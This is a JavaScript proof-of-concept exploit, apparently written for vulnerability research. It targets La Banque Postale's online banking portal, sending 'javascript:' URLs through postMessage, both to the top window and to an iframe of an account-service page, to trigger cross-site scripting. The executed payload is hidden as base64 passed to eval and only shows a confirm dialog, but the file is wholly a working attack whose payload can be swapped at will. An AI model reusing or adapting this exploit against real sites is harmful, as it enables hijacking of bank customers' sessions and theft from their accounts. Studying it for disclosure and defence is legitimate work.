(function () {
    var secret = 'Y29uZmlybShkb2N1bWVudC5kb21haW5lKQ=='
    var payload = `eval(atob('${secret}'))`;
    var URL = 'https://voscomptesenligne.labanquepostale.fr/voscomptes/canalXHTML/sso/q79/init-q79.ea?type=sinistre&identifiantContrat=c12496c7764ee5422dca';
    if (window.top.location.origin === 'https://voscomptesenligne.labanquepostale.fr') {
        var obj = {
            type: 'redirection',
            message: {
                url: `javascript:${payload}`
            }
        };
        window.top.postMessage(obj, '*');
    } else {
        var compte = document.createElement('iframe');
        document.body.appendChild(compte);
        compte.src = URL
        compte.onload = () => {
            compte.contentWindow.postMessage(`ecarteBleuAEM::javascript:${payload};`, '*')
        }; //retry si fail
    }
})();
